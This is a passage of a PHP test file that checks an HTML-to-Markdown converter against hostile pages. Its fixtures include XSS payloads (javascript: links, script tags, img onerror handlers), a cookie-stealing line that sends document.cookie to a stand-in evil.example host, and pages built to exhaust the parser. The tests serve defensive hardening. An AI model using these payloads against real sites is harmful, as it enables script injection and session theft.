<?php

declare(strict_types=1);

namespace DDD\Tests\Infrastructure\Untrusted;

use DDD\Infrastructure\Untrusted\HtmlMarkdownConverter;
use DDD\Tests\Infrastructure\Untrusted\Fixtures\ConverterMarkdownChecker;
use DDD\Tests\Infrastructure\Untrusted\Fixtures\FailingRegularExpressionHtmlMarkdownConverter;
use DDD\Tests\Infrastructure\Untrusted\Fixtures\OverNestingHtmlMarkdownConverter;
use PHPUnit\Framework\TestCase;

/**
 * Hostile pages against the converter's guarantees: no link or image to anything but http(s), no raw HTML, the cap
 * held, time and memory bounded. The fixed pages are the escapes found by reviews; the generated ones mix hostile
 * fragments (markdown syntax, backtick and tilde runs, pipes, brackets, entities) into text, code, preformatted text,
 * links, tables, lists and quotes, each converted under many caps and read by {@see ConverterMarkdownChecker}.
 */
class HtmlMarkdownConverterHostileInputTest extends TestCase
{
    /** @var string[] Text fragments the generated pages are made of (HTML-escaped when written into a page) */
    protected const array HOSTILE_FRAGMENTS = [
        '[x](javascript:alert(1))', '<xss>', '`', '``', '```', '````', '~', '~~~', '|', '\\', ']', '[', '(', ')', '*', '**',
        '_', '#', '-', '1.', '1', '.', '>', '&lt;xss&gt;', '!', "\n", ' ', 'x', 'word', '![i](javascript:alert(2))',
        '[r]: javascript:alert(3)', '<javascript:alert(4)>', '---', '===', ':--', '    ', "\t", '\\`', '|---|---|',
        '](javascript:alert(5))', '[r]', '+', '=', '&', 'amp;', '"', "'", '<!--', '-->', '<script>alert(6)</script>',
        'javascript:alert(7)', '://', '1)', '&#60;', '\\|', '~~~ ', '```js', 'www.', 'WWW.x', 'www.x.example', 'a@b.example',
        '@', 'x@', 'ftp://h.example/', '1ftp://', 'http://h.example/a', 'https://h.example/', 'xmpp:', 'mailto:',
        'javascript://', '&#64;', '&#58;', 'h.example', 'ww', 'w.', ':--|', '| :-- |', ':', ':-', '$', '$$',
    ];

    /** @var string[] Link targets of the generated pages */
    protected const array HOSTILE_HREFS = [
        'https://ok.example/a', '/rel', '?q=1', '#frag', 'javascript:alert(8)', 'data:text/html,x', '//net.example/p',
        'https://ok.example/a\\', 'https://ok.example/)(', 'https://ok.example/|x', 'https://ok.example/`x',
        " java\tscript:alert(9)", 'mailto:a@b.example', 'https://ok.example/]x[', '', 'https://ok.example/a b<c>"d\'e',
        'https://good.example&amp;#64;evil.example/', 'https://ok.example/?a=1&b=2&#64;', 'https://www.ok.example/@x',
    ];

    protected const array INLINE_TAGS = ['span', 'b', 'i', 'em', 'strong', 'a', 'code', 'u', 'kbd'];

    protected const array BLOCK_TAGS = ['p', 'div', 'pre', 'ul', 'ol', 'blockquote', 'table', 'h1', 'h3', 'section', 'li'];

    /**
     * @return array<string, array{string}>
     */
    public static function provideEscapesFoundByReviews(): array
    {
        return [
            'F3 tildes from split text nodes open a fence that a pre closes' => [
                "<p><span>~</span><span>~</span><span>~</span></p><pre>\n~~~\n\n[click](javascript:alert(1))\n\n&lt;img src=x onerror=alert(1)&gt;\n</pre>",
            ],
            'F3 tildes split by comments' => ["<p>~<!-- -->~<!-- -->~</p><pre>\n~~~\n\n[click](javascript:alert(1))\n</pre>"],
            'F4a a table forged from text and code' => [
                '<p>|h1|h2|h3|<br>|---|---|---|<br><code>a | [click](javascript:alert(1)) | &lt;img src=x onerror=alert(1)&gt;</code></p>',
            ],
            'F4a a delimiter row without a leading pipe' => [
                '<p>h1 | h2 | h3<br>:-- | --- | ---<br><code>a | [click](javascript:alert(1)) | &lt;img src=x onerror=alert(1)&gt;</code></p>',
            ],
            'F4b a table that loses its blank line in an orphan item' => ['<li>x<table><tr><td>a</td></tr></table></li><code>&lt;xss&gt;|</code>'],
            'F4b a table in a nested item' => ['<ul><li>x<ul><li>y<table><tr><td>a</td></tr></table></li></ul></li></ul><code>&lt;xss&gt;|</code>'],
            'F5 a link without a target merges backtick runs' => [
                '<p><a name="x"><code>x</code></a><code>`[click](javascript:alert(1)) &lt;img src=x onerror=alert(1)&gt;</code></p>',
            ],
            'F5 a pre inside a link without a target' => ['<a href="#top"><pre>[click](javascript:alert(1))</pre></a><code>y</code>'],
            'F6 a target ending in a backslash' => ['<a href="https://ok.example/a\\">x</a><code>)&lt;xss&gt;</code>'],
            'F9 an image forged from a link' => ['<p>!<a href="https://attacker.example/p.png">alt</a></p>'],
            'a pre in a list item' => ["<ul><li><pre>a\n\n[q](javascript:q)\n\n&lt;xss&gt;</pre></li><li>b</li></ul><p>after</p>"],
            'a pre in a quote in an item' => ["<ol><li><blockquote><pre>```\n[q](javascript:q)\n</pre></blockquote></li></ol>"],
            'a table in a quote' => ['<blockquote><table><tr><td>a|b</td></tr></table></blockquote>&lt;xss&gt;|'],
            'code starting a line in a paragraph' => ['<p>x<br><code>- [y](javascript:y)</code><br><code># h</code><br><code>1. z</code></p>'],
        ];
    }

    /**
     * @dataProvider provideEscapesFoundByReviews
     */
    public function testEscapesFoundByReviewsStayText(string $html): void
    {
        $fullMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/dir/page')->markdown;
        $this->assertSame([], ConverterMarkdownChecker::findViolations($fullMarkdown), $fullMarkdown);
        for ($maxMarkdownCharacters = 0; $maxMarkdownCharacters <= mb_strlen($fullMarkdown); $maxMarkdownCharacters++) {
            $markdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/dir/page', maxMarkdownCharacters: $maxMarkdownCharacters)->markdown;
            $this->assertLessThanOrEqual($maxMarkdownCharacters, mb_strlen($markdown));
            $this->assertSame([], ConverterMarkdownChecker::findViolations($markdown), $maxMarkdownCharacters . ': ' . json_encode($markdown));
        }
    }

    public function testTheReviewedEscapesComeOutAsText(): void
    {
        $tildeMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown(
            "<p><span>~</span><span>~</span><span>~</span></p><pre>\n~~~\n[click](javascript:alert(1))\n</pre>",
            'https://example.com/'
        )->markdown;
        $this->assertSame("\\~\\~\\~\n\n```\n~~~\n[click](javascript:alert(1))\n```", $tildeMarkdown);

        $tableMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown('<li>x<table><tr><td>a</td></tr></table></li><code>&lt;xss&gt;|</code>', 'https://example.com/')->markdown;
        $this->assertSame("x\n\n| a |\n| --- |\n\n&lt;xss&gt;\\|", $tableMarkdown);

        $backslashMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown('<a href="https://ok.example/a\\">x</a><code>)&lt;xss&gt;</code>', 'https://example.com/')->markdown;
        $this->assertSame('[x](https://ok.example/a%5C)\\)&lt;xss&gt;', $backslashMarkdown);

        $imageMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown('<p>!<a href="https://attacker.example/p.png">alt</a></p>', 'https://example.com/')->markdown;
        $this->assertSame('\\![alt](https://attacker.example/p.png)', $imageMarkdown);

        $encodedTarget = HtmlMarkdownConverter::convertHtmlToMarkdown('<a href="https://ok.example/a|c\'d&quot;e(f)`g{h}\\i^j&lt;k&gt;ü">t</a>', 'https://example.com/')->markdown;
        $this->assertSame('[t](https://ok.example/a%7Cc%27d%22e%28f%29%60g%7Bh%7D%5Ci%5Ej%3Ck%3E%C3%BC)', $encodedTarget);
    }

    public function testGeneratedHostilePagesRenderNoForeignLinkAndNoRawHtml(): void
    {
        mt_srand(4242);
        $checkedConversionCount = 0;
        for ($pageNumber = 0; $pageNumber < 400; $pageNumber++) {
            $html = '<body>';
            for ($topNodeCount = mt_rand(1, 6); $topNodeCount > 0; $topNodeCount--) {
                $html .= $this->generateHostileNode(0);
            }
            $html .= '</body>';
            $fullMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/dir/page')->markdown;
            $caps = [HtmlMarkdownConverter::DEFAULT_MAX_MARKDOWN_CHARACTERS];
            $fullLength = mb_strlen($fullMarkdown);
            for ($capNumber = 0; $capNumber < 6 && $fullLength > 1; $capNumber++) {
                $caps[] = mt_rand(1, $fullLength - 1);
            }
            foreach ($caps as $maxMarkdownCharacters) {
                $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/dir/page', maxMarkdownCharacters: $maxMarkdownCharacters);
                $caseName = 'cap ' . $maxMarkdownCharacters . ' of ' . json_encode($html) . ': ' . json_encode($htmlMarkdown->markdown);
                $this->assertLessThanOrEqual($maxMarkdownCharacters, mb_strlen($htmlMarkdown->markdown), $caseName);
                $this->assertTrue(mb_check_encoding($htmlMarkdown->markdown, 'UTF-8'), $caseName);
                $this->assertSame([], ConverterMarkdownChecker::findViolations($htmlMarkdown->markdown), $caseName);
                $checkedConversionCount++;
            }
        }
        $this->assertGreaterThan(2000, $checkedConversionCount);
    }

    public function testGeneratedHostilePlainTextStaysText(): void
    {
        mt_srand(77);
        for ($textNumber = 0; $textNumber < 300; $textNumber++) {
            $text = '';
            for ($fragmentCount = mt_rand(1, 30); $fragmentCount > 0; $fragmentCount--) {
                $text .= static::HOSTILE_FRAGMENTS[mt_rand(0, count(static::HOSTILE_FRAGMENTS) - 1)];
            }
            $maxMarkdownCharacters = mt_rand(0, 400);
            $markdown = HtmlMarkdownConverter::convertPlainTextToMarkdown($text, 'https://example.com/t.txt', maxMarkdownCharacters: $maxMarkdownCharacters)->markdown;
            $this->assertLessThanOrEqual($maxMarkdownCharacters, mb_strlen($markdown));
            $this->assertSame([], ConverterMarkdownChecker::findViolations($markdown), json_encode($text) . ': ' . json_encode($markdown));
        }
    }

    public function testTheTitleIsOneLineOfEscapedText(): void
    {
        $title = HtmlMarkdownConverter::convertHtmlToMarkdown("<title>[x](javascript:alert(1))\n# &lt;b&gt; | t</title><body>x</body>", 'https://example.com/')->title;

        $this->assertSame('\\[x\\]\\(javascript:alert\\(1\\)\\) # &lt;b&gt; \\| t', $title);
        $this->assertSame([], ConverterMarkdownChecker::findViolations('# ' . $title));
        $this->assertSame('\\- dash', HtmlMarkdownConverter::convertHtmlToMarkdown('<title> - dash</title>', 'https://example.com/')->title);
    }

    public function testOnlyTextEncodingsAreDecoded(): void
    {
        foreach (['utf-7', 'UTF-7', 'base64', 'html-entities', 'uuencode', 'quoted-printable', 'utf7-imap', 'utf-16'] as $refusedCharset) {
            $html = '<html><head><meta charset="' . $refusedCharset . '"></head><body><p>+ADw-b+AD4-x PGI+eDwvYj4= &amp;#60;b</p></body></html>';
            $markdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/')->markdown;
            $this->assertSame('\\+ADw-b+AD4-x PGI+eDwvYj4= &amp;#60;b', $markdown, $refusedCharset);
            $this->assertSame('a+ADw-b', HtmlMarkdownConverter::convertPlainTextToMarkdown('a+ADw-b', 'https://example.com/', $refusedCharset)->markdown, $refusedCharset);
        }
        $this->assertSame('Käse €', HtmlMarkdownConverter::convertPlainTextToMarkdown("K\xE4se \x80", 'https://example.com/', 'ISO-8859-1')->markdown);
        $this->assertSame('Привет', HtmlMarkdownConverter::convertPlainTextToMarkdown("\xF0\xD2\xC9\xD7\xC5\xD4", 'https://example.com/', 'koi8-r')->markdown);
        $this->assertSame('日本', HtmlMarkdownConverter::convertPlainTextToMarkdown("\x93\xFA\x96\x7B", 'https://example.com/', 'Shift_JIS')->markdown);
    }

    public function testNestedQuotesAndListsOverLongPreformattedTextStayLinear(): void
    {
        $nestedPages = [
            'blockquote x 60' => '<body>' . str_repeat('<blockquote>', 60) . '<pre>' . str_repeat(')[', 49000) . '</pre>',
            'list x 30' => '<body>' . str_repeat('<ul><li>', 30) . '<pre>' . str_repeat(')[', 49000) . '</pre>',
            'text of )[ in quotes' => '<body>' . str_repeat('<blockquote>', 60) . '<p>' . str_repeat(')[ ', 30000) . '</p>',
        ];
        foreach ($nestedPages as $pageName => $html) {
            $startedAt = microtime(true);
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/');
            $this->assertLessThan(1.0, microtime(true) - $startedAt, $pageName . ' (' . strlen($html) . ' bytes) took too long');
            $this->assertLessThanOrEqual(HtmlMarkdownConverter::DEFAULT_MAX_MARKDOWN_CHARACTERS, mb_strlen($htmlMarkdown->markdown));
            $this->assertSame([], ConverterMarkdownChecker::findViolations($htmlMarkdown->markdown), $pageName);
        }
    }

    public function testPlainTextIsReadOnlyUpToItsCaps(): void
    {
        $hostileTexts = [
            'line ends only' => str_repeat("\n", 5 * 1024 * 1024),
            'short lines' => str_repeat("a\n", 2 * 1024 * 1024),
            'one long line' => str_repeat('a ', 2 * 1024 * 1024),
            'carriage returns and blanks' => str_repeat("\r\n \t\r", 1024 * 1024),
        ];
        foreach ($hostileTexts as $textName => $text) {
            gc_collect_cycles();
            memory_reset_peak_usage();
            $memoryBefore = memory_get_usage();
            $startedAt = microtime(true);
            $htmlMarkdown = HtmlMarkdownConverter::convertPlainTextToMarkdown($text, 'https://example.com/t.txt', maxMarkdownCharacters: 1000);
            $peakGrowthBytes = memory_get_peak_usage() - $memoryBefore;

            $this->assertLessThan(1.0, microtime(true) - $startedAt, $textName);
            $this->assertLessThanOrEqual(1000, mb_strlen($htmlMarkdown->markdown), $textName);
            // copies of the input cut to its byte cap (cut, converted, normalised), nothing that grows with the line count
            $this->assertLessThan(4 * HtmlMarkdownConverter::DEFAULT_MAX_HTML_BYTES, $peakGrowthBytes, $textName . ': ' . round($peakGrowthBytes / 1048576, 1) . ' MB');
            $this->assertTrue($htmlMarkdown->isTruncated || $textName === 'line ends only' || $textName === 'carriage returns and blanks', $textName);
        }
        $this->assertTrue(HtmlMarkdownConverter::convertPlainTextToMarkdown(str_repeat('b', 300), 'https://example.com/', maxTextBytes: 100)->isTruncated);
    }

    public function testMarkupWithoutTextCostsNoMemoryBeyondTheCap(): void
    {
        $htmlPages = [
            'empty lists' => str_repeat('<ul></ul>', 40000),
            'lists of empty items' => str_repeat('<ul><li> </li></ul>', 20000),
            'nested empty quotes' => str_repeat('<blockquote><p> </p></blockquote>', 20000),
            'breaks in items' => str_repeat('<ul><li>x<br><br><br></li></ul>', 15000),
            'white space between spans' => str_repeat("<span> </span>\n", 45000),
        ];
        foreach ($htmlPages as $pageName => $html) {
            gc_collect_cycles();
            memory_reset_peak_usage();
            $memoryBefore = memory_get_usage();
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown('<body>' . $html . '</body>', 'https://example.com/', maxMarkdownCharacters: 1000);
            $peakGrowthBytes = memory_get_peak_usage() - $memoryBefore;

            $this->assertLessThanOrEqual(1000, mb_strlen($htmlMarkdown->markdown), $pageName);
            // the input copies before parsing aside, nothing is built beyond the cap
            $this->assertLessThan(6 * 1024 * 1024, $peakGrowthBytes, $pageName . ': ' . round($peakGrowthBytes / 1048576, 1) . ' MB');
        }
    }

    public function testTheParserGetsBoundedMarkupOnly(): void
    {
        $attributeNames = '';
        for ($attributeNumber = 0; strlen($attributeNames) < 1500000; $attributeNumber++) {
            $attributeNames .= 'a' . base_convert((string)$attributeNumber, 10, 36) . ' ';
        }
        $fewAttributes = implode(' ', array_slice(explode(' ', $attributeNames), 0, HtmlMarkdownConverter::MAX_TAG_ATTRIBUTES));
        $htmlPages = [
            // the parser compares every attribute of a tag with the ones before it: minutes for this tag alone
            'one tag of many attributes' => '<body><p>before</p><p ' . $attributeNames . '>x</p>',
            'many tags of many attributes' => '<body><p>before</p>' . str_repeat('<p ' . $fewAttributes . '>x</p>', 2000),
            'many tags' => '<body><p>before</p>' . str_repeat('<p>', 600000),
            'quoted values hiding no tag end' => '<body><p>before</p>' . str_repeat('<p a=">" b=\'>\' ' . $fewAttributes . '>x</p>', 1000),
        ];
        foreach ($htmlPages as $pageName => $html) {
            $startedAt = microtime(true);
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/');
            $this->assertLessThan(1.5, microtime(true) - $startedAt, $pageName);
            $this->assertTrue($htmlMarkdown->isTruncated, $pageName);
            $this->assertStringStartsWith('before', $htmlMarkdown->markdown, $pageName);
        }
        $withinLimits = '<body>' . str_repeat('<p a b c>x</p>', 1000);
        $this->assertFalse(HtmlMarkdownConverter::convertHtmlToMarkdown($withinLimits, 'https://example.com/')->isTruncated);
    }

    public function testLongNamesReachTheParserAsNoUncountedAttributes(): void
    {
        // the parser reads at most 100 characters of a name and parses the rest as further attributes
        $runOfLongNames = '';
        for ($nameNumber = 0; strlen($runOfLongNames) < 2090000; $nameNumber++) {
            $runOfLongNames .= str_pad((string)$nameNumber, 100, 'a', STR_PAD_LEFT);
        }
        $htmlPages = [
            'distinct 100-character names without spaces' => '<body><p>before</p><p ' . $runOfLongNames . '>x</p><p>after</p>',
            'a tag name of 2 MB' => '<body><p>before</p><p' . str_repeat('a', 2000000) . ' hidden>x</p><p>after</p>',
            'an end tag name of 2 MB' => '<body><p>before</p></p' . str_repeat('a', 2000000) . '><p>after</p>',
        ];
        foreach ($htmlPages as $pageName => $html) {
            $startedAt = microtime(true);
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/');
            $this->assertLessThan(0.5, microtime(true) - $startedAt, $pageName);
            $this->assertStringStartsWith('before', $htmlMarkdown->markdown, $pageName);
            $this->assertStringContainsString('after', $htmlMarkdown->markdown, $pageName);
        }
        $longAttributeName = str_repeat('a', HtmlMarkdownConverter::MAX_MARKUP_NAME_BYTES + 1);
        $this->assertStringContainsString(
            'shown',
            HtmlMarkdownConverter::convertHtmlToMarkdown('<body><p ' . $longAttributeName . 'hidden>shown</p>', 'https://example.com/')->markdown
        );
    }

    public function testNestingThePageCannotEndTheParse(): void
    {
        $htmlPages = [
            'nested divisions' => '<body><p>before</p>' . str_repeat('<div>', 256) . 'deep text' . str_repeat('</div>', 256) . '<p>after</p>',
            'end tags the parser ignores' => '<body><p>before</p>' . str_repeat('<b><div></b>', 300) . 'deep text<p>after</p>',
            'paragraphs closed by headings' => '<body><p>before</p>' . str_repeat('<p><h1>h</h1>' . str_repeat('<span>', 50) . 'deep text</p>', 20) . '<p>after</p>',
            'unclosed list items' => '<body><p>before</p><ul>' . str_repeat('<li>deep text', 400) . '</ul><p>after</p>',
        ];
        foreach ($htmlPages as $pageName => $html) {
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/');
            $this->assertStringStartsWith('before', $htmlMarkdown->markdown, $pageName);
            // `</b>` never closes the `<div>` above it (as in browsers): `after` may stay inside the bold elements
            $this->assertStringContainsString('deep text', $htmlMarkdown->markdown, $pageName);
            $this->assertStringEndsWith('after', rtrim($htmlMarkdown->markdown, '*'), $pageName);
            $this->assertFalse($htmlMarkdown->isTruncated, $pageName);
        }
        $unclosedListItems = HtmlMarkdownConverter::convertHtmlToMarkdown('<body><ul>' . str_repeat('<li>item', 400) . '</ul>', 'https://example.com/');
        $this->assertSame(400, substr_count($unclosedListItems->markdown, '- item'));
    }

    /**
     * @return string[][] pages with a stray or crossed end tag the parser and browsers ignore: [page with it, same page
     *                    without the stray end tag]
     */
    public static function provideStrayEndTagPages(): array
    {
        $paragraph = static fn(string $word): string => '<p>' . trim(str_repeat($word . ' ', 12)) . '.</p>';
        return [
            'unclosed anchor wrapper, stray </a> in main' => [
                '<body><a name="top"><div id="wrap"><main><h1>Article</h1>' . $paragraph('alpha') . $paragraph('beta') . $paragraph('gamma')
                . '<p>See <a href="/x">this</a></a> page.</p>' . $paragraph('delta') . $paragraph('epsilon') . $paragraph('zeta') . '</main></div></body>',
                '<body><a name="top"><div id="wrap"><main><h1>Article</h1>' . $paragraph('alpha') . $paragraph('beta') . $paragraph('gamma')
                . '<p>See <a href="/x">this</a> page.</p>' . $paragraph('delta') . $paragraph('epsilon') . $paragraph('zeta') . '</main></div></body>',
            ],
            'unclosed span wrapper, stray </span> in article' => [
                '<body><span class="page"><div id="wrap"><article><h1>Article</h1>' . $paragraph('alpha') . $paragraph('beta') . $paragraph('gamma')
                . '<p><span>note</span></span> text</p>' . $paragraph('delta') . $paragraph('epsilon') . '</article></div></body>',
                '<body><span class="page"><div id="wrap"><article><h1>Article</h1>' . $paragraph('alpha') . $paragraph('beta') . $paragraph('gamma')
                . '<p><span>note</span> text</p>' . $paragraph('delta') . $paragraph('epsilon') . '</article></div></body>',
            ],
            'paragraph end tag inside a cell' => [
                '<body><p>intro<table><tr><td>a</p></td><td>b</td></tr><tr><td>c</td><td>d</td></tr></table>',
                '<body><p>intro<table><tr><td>a</td><td>b</td></tr><tr><td>c</td><td>d</td></tr></table>',
            ],
            'font and center table layout, stray </font>' => [
                '<body><font face="x"><center><table><tr><td>menu</td><td><table><tr><th>Name</th><th>Price</th></tr><tr><td>A <font color=red>new</font></font></td>'
                . '<td>1</td></tr><tr><td>B</td><td>2</td></tr><tr><td>C</td><td>3</td></tr></table></td></tr></table></center></body>',
                '<body><font face="x"><center><table><tr><td>menu</td><td><table><tr><th>Name</th><th>Price</th></tr><tr><td>A <font color=red>new</font></td>'
                . '<td>1</td></tr><tr><td>B</td><td>2</td></tr><tr><td>C</td><td>3</td></tr></table></td></tr></table></center></body>',
            ],
        ];
    }

    /**
     * @dataProvider provideStrayEndTagPages
     */
    public function testAnEndTagNeverClosesAnElementOfHigherEndPriority(string $htmlWithStrayEndTag, string $htmlWithoutStrayEndTag): void
    {
        $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($htmlWithStrayEndTag, 'https://example.com/');
        $this->assertSame(HtmlMarkdownConverter::convertHtmlToMarkdown($htmlWithoutStrayEndTag, 'https://example.com/')->markdown, $htmlMarkdown->markdown);
        $this->assertFalse($htmlMarkdown->isTruncated);
    }

    public function testEndTagsBlockedAtTheNestingCapStayLinear(): void
    {
        $html = '<x-a><div>' . str_repeat('<span>', HtmlMarkdownConverter::MAX_PARSER_NESTING_DEPTH - 2) . str_repeat('</x-a>', 99700) . 'end';
        $startTime = microtime(true);
        $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/');
        $this->assertLessThan(1.0, microtime(true) - $startTime);
        $this->assertStringContainsString('end', $htmlMarkdown->markdown);
    }

    public function testDocumentElementsInsideOpenElementsCannotDefeatTheNestingCap(): void
    {
        $htmlPages = [
            'body below sections' => '<title>t</title>' . str_repeat('<section>', 60) . '<body><p>start</p>' . str_repeat('</section>', 60)
                . str_repeat('<div>', 200) . 'deep text',
            'body after its end tag' => '<body><p>start</p></body>' . str_repeat('<section>', 60) . '<body>' . str_repeat('</section>', 60)
                . str_repeat('<div>', 200) . 'deep text',
            'frameset with content' => '<frameset><p>start</p>' . str_repeat('<section>', 60) . str_repeat('</section>', 60)
                . str_repeat('<div>', 200) . 'deep text',
        ];
        foreach ($htmlPages as $pageName => $html) {
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/');
            $this->assertStringStartsWith('start', $htmlMarkdown->markdown, $pageName);
            $this->assertStringEndsWith('deep text', $htmlMarkdown->markdown, $pageName);
        }
        $this->assertSame(
            "before\n\nafter",
            HtmlMarkdownConverter::convertHtmlToMarkdown('<html><body><p>before</p></body></html><p>after', 'https://example.com/')->markdown
        );
    }

    public function testAPageTheParserDidNotReadToItsEndIsMarkedTruncated(): void
    {
        $htmlMarkdown = OverNestingHtmlMarkdownConverter::convertHtmlToMarkdown('<p>ignored</p>', 'https://example.com/');
        $this->assertStringStartsWith('start', $htmlMarkdown->markdown);
        $this->assertTrue($htmlMarkdown->isTruncated);
        $this->assertFalse(HtmlMarkdownConverter::convertHtmlToMarkdown('<p>complete</p>', 'https://example.com/')->isTruncated);
    }

    public function testTagsLeftOutPastTheNestingCapKeepTheTextApart(): void
    {
        $html = '<body>' . str_repeat('<div>', HtmlMarkdownConverter::MAX_PARSER_NESTING_DEPTH + 5) . '<p>deep text</p><p>tail</p>';
        $this->assertSame('deep text tail', HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/')->markdown);
    }

    public function testAPageWithoutBodyTagKeepsItsContent(): void
    {
        $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown(
            '<!DOCTYPE html><title>T</title><main><h1>Head</h1><p>Hello world</p></main>',
            'https://example.com/'
        );
        $this->assertSame('T', $htmlMarkdown->title);
        $this->assertSame("# Head\n\nHello world", $htmlMarkdown->markdown);
    }

    public function testTextAfterEmptyHtml5ElementsIsKept(): void
    {
        $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown(
            '<body><div>before <embed src="x.swf"> after embed</div><p>a<wbr>b</p>'
            . '<video><source src="v.mp4"><track src="t.vtt"></video><p>after media</p>',
            'https://example.com/'
        );
        $this->assertSame("before after embed\n\nab\n\nafter media", $htmlMarkdown->markdown);
    }

    public function testGfmAutolinksSwallowNoEscapeAndReachNoOtherScheme(): void
    {
        // N1: cmark-gfm and pandoc's gfm run `www.` up to the next `<`, backslash included: `\<` became a raw `<`
        $cookieMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown(
            "<p>See www.x.example&lt;javascript:location='https://evil.example/?'+document.cookie//&gt;</p>",
            'https://example.com/'
        )->markdown;
        $this->assertSame("See www&#46;x.example&lt;javascript:location='https://evil.example/?'+document.cookie//&gt;", $cookieMarkdown);
        $autolinkPages = [
            'image handler' => '<p>www.x.example&lt;img src=x onerror="location=1" x=&gt;</p>',
            'script in code' => '<p><code>www.x.example&lt;script src=https://evil.example/x.js x=&gt;</code></p>',
            'script in a cell' => '<table><tr><td>https://x.example/&lt;script src=https://evil.example/x.js x=&gt;</td></tr></table>',
            'split over nodes' => '<p><span>ww</span>w.x.example&lt;b&gt; <i>http</i>s://x.example/&lt;b&gt; <b>ft</b>p://x.example/</p>',
            // N6: no e-mail, xmpp, ftp or www link of the page's text
            'addresses' => '<p>write to attacker@evil.example, mailto:a@evil.example, xmpp:a@evil.example/x, '
                . 'ftp://evil.example/x, 1ftp://evil.example/, www.evil.example, WWW.EVIL.EXAMPLE, x.www.evil.example</p>',
            'address in a link text' => '<p><a href="https://ok.example/">mail attacker@evil.example</a></p>',
        ];
        foreach ($autolinkPages as $pageName => $html) {
            $htmlMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown('<title>t www.x.example&lt;b&gt; a@b.example</title>' . $html, 'https://example.com/');
            $this->assertSame([], ConverterMarkdownChecker::findViolations($htmlMarkdown->markdown), $pageName . ': ' . $htmlMarkdown->markdown);
            $this->assertSame([], ConverterMarkdownChecker::findViolations('# ' . $htmlMarkdown->title), $pageName . ' title: ' . $htmlMarkdown->title);
            $this->assertStringNotContainsString('\\<', $htmlMarkdown->markdown, $pageName);
            $plainMarkdown = HtmlMarkdownConverter::convertPlainTextToMarkdown(html_entity_decode(strip_tags($html)), 'https://example.com/')->markdown;
            $this->assertSame([], ConverterMarkdownChecker::findViolations($plainMarkdown), $pageName . ' as plain text: ' . $plainMarkdown);
        }
        $this->assertSame(
            'write to a@&#8203;evil.example, ftp&#58;//x.example and https://ok.example/a',
            HtmlMarkdownConverter::convertPlainTextToMarkdown('write to a@evil.example, ftp://x.example and https://ok.example/a', 'https://example.com/')->markdown
        );
        // the checker sees what the renderers see
        $this->assertNotSame([], ConverterMarkdownChecker::findViolations('See www.x.example\\<javascript:alert\\(1\\)//\\>'));
        $this->assertNotSame([], ConverterMarkdownChecker::findViolations('write to a\\@evil.example'));
        $this->assertNotSame([], ConverterMarkdownChecker::findViolations('get ftp://evil.example/x'));
    }

    public function testEntitiesInALinkTargetStayCharacters(): void
    {
        // N7: a renderer decodes `&#64;` in a target: the link went to evil.example instead of the page's target
        $markdown = HtmlMarkdownConverter::convertHtmlToMarkdown(
            '<a href="https://good.example&amp;#64;evil.example/">x</a> <a href="https://ok.example/?a=1&amp;b=2">q</a>',
            'https://example.com/'
        )->markdown;
        $this->assertSame('[x](https://good.example&amp;#64;evil.example/) [q](https://ok.example/?a=1&amp;b=2)', $markdown);
        $this->assertSame([], ConverterMarkdownChecker::findViolations($markdown));
        preg_match_all('/\]\(([^)]*)\)/', $markdown, $targetMatches);
        // what a CommonMark renderer makes of the targets: the page's URLs, character for character
        $renderedTargets = array_map(static fn(string $target): string => html_entity_decode($target, ENT_QUOTES | ENT_HTML5), $targetMatches[1]);
        $this->assertSame(['https://good.example&#64;evil.example/', 'https://ok.example/?a=1&b=2'], $renderedTargets);
        $this->assertStringStartsWith('good.example', (string)parse_url($renderedTargets[0], PHP_URL_HOST));
        $this->assertSame([], array_filter($renderedTargets, static fn(string $target): bool => str_contains((string)parse_url($target, PHP_URL_HOST), 'evil')));
    }

    public function testATableCannotBeForgedWithOneColumn(): void
    {
        // N8: a header line and a delimiter row of one column make a table
        $markdown = HtmlMarkdownConverter::convertHtmlToMarkdown('<p>a | b<br>:--<br>row | x</p>', 'https://example.com/')->markdown;
        $this->assertSame("a \\| b\n\\:--\nrow \\| x", $markdown);
        $this->assertSame([], ConverterMarkdownChecker::findViolations($markdown));
        // a longer line cut by the cap must not leave a delimiter row either
        $html = '<p>head<br>:--===x and more text</p>';
        for ($maxMarkdownCharacters = 1; $maxMarkdownCharacters < 40; $maxMarkdownCharacters++) {
            $cutMarkdown = HtmlMarkdownConverter::convertHtmlToMarkdown($html, 'https://example.com/', maxMarkdownCharacters: $maxMarkdownCharacters)->markdown;
            $this->assertSame([], ConverterMarkdownChecker::findViolations($cutMarkdown), $maxMarkdownCharacters . ': ' . $cutMarkdown);
        }
        $this->assertNotSame([], ConverterMarkdownChecker::findViolations("a \\| b\n:--"));
    }

    public function testMarkupThatHidesTagsFromAPrescanCannotPassTheCaps(): void
    {
        // N2: the prescan read `<x a="` inside a comment as a tag and skipped the rest; the parser saw every attribute
        $uniqueAttributes = '';
        for ($attributeNumber = 0; strlen($uniqueAttributes) < 2000000; $attributeNumber++) {
